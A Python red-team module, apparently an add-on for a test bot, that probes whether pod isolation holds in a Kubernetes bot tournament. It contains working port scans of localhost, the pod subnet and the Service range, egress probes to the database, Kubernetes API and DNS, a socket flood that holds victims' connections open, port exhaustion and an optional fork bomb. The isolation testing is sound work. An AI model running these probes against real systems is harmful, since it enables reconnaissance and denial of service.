"""
redteam_probes.py - a deliberately hostile bot add-on, to check that match
isolation works. NEVER submit it to a real tournament.

It tries, from inside a bot pod, every way we know for one bot to hurt the
other bot or the judge, and prints one line per attempt:

    REDTEAM <probe>: <what happened>

Expected results with the isolated setup (one pod per bot, per-half policies):
    localhost-scan      only our own port is open
    pod-network-scan    no other pod answers on 8080
    service-scan        no Service answers on 8080 (off unless SCAN_SERVICES)
    egress              every target is blocked or times out (Postgres, DNS, internet, API)
    dev-shm             only our own files in /dev/shm
    port-squat          many ports bound (harmless: they are in our own pod)
    fork-bomb           stops at the pod's process limit (off unless FORK_BOMB)

How to use it: see README.md next to this file.
"""

from __future__ import annotations

import asyncio
import ipaddress
import os
import socket
import threading
import time

# ---- Settings: edit before building the test bot --------------------------
EGRESS_TARGETS = [
    ("postgres on the node", "10.206.0.3", 5432),   # the VM's IP from SCHEDULER.md
    ("kubernetes API", "10.43.0.1", 443),           # k3s default Service IP
    ("cluster DNS", "10.43.0.10", 53),              # k3s default kube-dns IP
    ("internet", "1.1.1.1", 443),
]
DNS_NAMES = ["kubernetes.default.svc.cluster.local", "example.com"]
SCAN_SERVICES = True          # sweep the Service range (10.43.0.0/16) on 8080; takes a few minutes
SERVICE_CIDR = "10.43.0.0/16"
SQUAT_PORTS = True            # bind every free port (also uses up the outbound port range)
FORK_BOMB = False             # only turn on once pod-max-pids is set on the node!
FLOOD_SECONDS = 30            # hammer anything we manage to reach, for this long
# ---------------------------------------------------------------------------

MY_PORT = int(os.environ.get("PORT", "5008"))
_held: list = []              # keep sockets/processes alive for the whole half


def report(probe: str, result: str) -> None:
    print(f"REDTEAM {probe}: {result}", flush=True)


def localhost_scan() -> list[int]:
    open_ports = []
    for port in range(1, 65536):
        if port == MY_PORT:
            continue
        s = socket.socket()
        s.settimeout(0.05)
        try:
            if s.connect_ex(("127.0.0.1", port)) == 0:
                open_ports.append(port)
        finally:
            s.close()
    report("localhost-scan", f"other open ports: {open_ports or 'none'} (own port {MY_PORT})")
    return open_ports


async def _sweep(hosts: list[str], port: int, timeout: float = 0.5) -> list[str]:
    limit = asyncio.Semaphore(256)
    reached = []

    async def one(host: str) -> None:
        async with limit:
            try:
                _, writer = await asyncio.wait_for(asyncio.open_connection(host, port), timeout)
                writer.close()
                reached.append(host)
            except (OSError, asyncio.TimeoutError):
                pass

    await asyncio.gather(*(one(h) for h in hosts))
    return reached


def my_ip() -> str:
    try:
        return socket.gethostbyname(socket.gethostname())
    except OSError:
        return "127.0.0.1"


def pod_network_scan() -> list[str]:
    me = my_ip()
    net = ipaddress.ip_network(f"{me}/24", strict=False)
    hosts = [str(h) for h in net.hosts() if str(h) != me]
    reached = asyncio.run(_sweep(hosts, 8080))
    report("pod-network-scan", f"from {me}: reached on 8080: {reached or 'none'}")
    return reached


def service_scan() -> list[str]:
    if not SCAN_SERVICES:
        report("service-scan", "skipped (SCAN_SERVICES = False)")
        return []
    hosts = [str(h) for h in ipaddress.ip_network(SERVICE_CIDR).hosts()]
    started = time.monotonic()
    reached = asyncio.run(_sweep(hosts, 8080, timeout=0.3))
    report("service-scan", f"{SERVICE_CIDR} on 8080 in {time.monotonic() - started:.0f}s: "
                           f"reached {reached or 'none'}")
    return reached


def egress() -> None:
    for label, host, port in EGRESS_TARGETS:
        s = socket.socket()
        s.settimeout(3)
        try:
            code = s.connect_ex((host, port))
            result = "CONNECTED (should be blocked!)" if code == 0 else f"blocked ({os.strerror(code)})"
        except OSError as exc:
            result = f"blocked ({exc})"
        finally:
            s.close()
        report("egress", f"{label} {host}:{port}: {result}")
    for name in DNS_NAMES:
        try:
            report("egress", f"DNS {name}: RESOLVED to {socket.gethostbyname(name)} (should fail!)")
        except OSError as exc:
            report("egress", f"DNS {name}: failed ({exc})")


def dev_shm() -> None:
    try:
        others = [f for f in os.listdir("/dev/shm") if not f.startswith("redteam")]
        with open("/dev/shm/redteam-fill", "wb") as f:
            f.write(b"\0" * 32 * 1024 * 1024)
        report("dev-shm", f"other files: {others or 'none'}; wrote 32 MiB")
    except OSError as exc:
        report("dev-shm", f"error: {exc}")


def flood(targets: list[tuple[str, int]]) -> None:
    if not targets:
        return
    report("flood", f"flooding {targets} for {FLOOD_SECONDS}s")
    end = time.monotonic() + FLOOD_SECONDS
    sent = 0
    while time.monotonic() < end:
        for host, port in targets:
            s = socket.socket()
            s.settimeout(0.2)
            try:
                s.connect((host, port))
                s.sendall(b"POST /act HTTP/1.1\r\nHost: x\r\nContent-Length: 1000000\r\n\r\n")
                _held.append(s)   # keep it open: ties up the victim's connection slots
                sent += 1
            except OSError:
                s.close()
    report("flood", f"{sent} connections opened")


def port_squat() -> None:
    if not SQUAT_PORTS:
        return
    bound = 0
    for port in range(1024, 65536):
        if port == MY_PORT:
            continue
        s = socket.socket()
        try:
            s.bind(("0.0.0.0", port))
            s.listen(1)
            _held.append(s)
            bound += 1
        except OSError:
            s.close()
    report("port-squat", f"bound {bound} ports")


def fork_bomb() -> None:
    if not FORK_BOMB:
        report("fork-bomb", "skipped (FORK_BOMB = False)")
        return
    count = 0
    try:
        while True:
            pid = os.fork()
            if pid == 0:
                time.sleep(3600)
                os._exit(0)
            count += 1
    except OSError as exc:
        report("fork-bomb", f"stopped after {count} processes: {exc}")


def run_all() -> None:
    time.sleep(2)   # let the server start first
    for name, probe in (("localhost-scan", localhost_scan), ("pod-network-scan", pod_network_scan),
                        ("egress", egress), ("dev-shm", dev_shm)):
        try:
            result = probe()
            if name == "localhost-scan":
                flood([("127.0.0.1", p) for p in result or []])
            elif name == "pod-network-scan":
                flood([(h, 8080) for h in result or []])
        except Exception as exc:   # one broken probe must not stop the others
            report(name, f"probe crashed: {type(exc).__name__}: {exc}")
    # Last: squatting and the fork bomb use up ports/processes, which would
    # break any probe that runs after them.
    for name, probe in (("service-scan", service_scan), ("port-squat", port_squat),
                        ("fork-bomb", fork_bomb)):
        try:
            result = probe()
            if name == "service-scan":
                flood([(h, 8080) for h in result or []])
        except Exception as exc:
            report(name, f"probe crashed: {type(exc).__name__}: {exc}")
    report("done", "all probes finished")


def start() -> None:
    """Call once from agent.py; the probes run in the background."""
    threading.Thread(target=run_all, name="redteam", daemon=True).start()
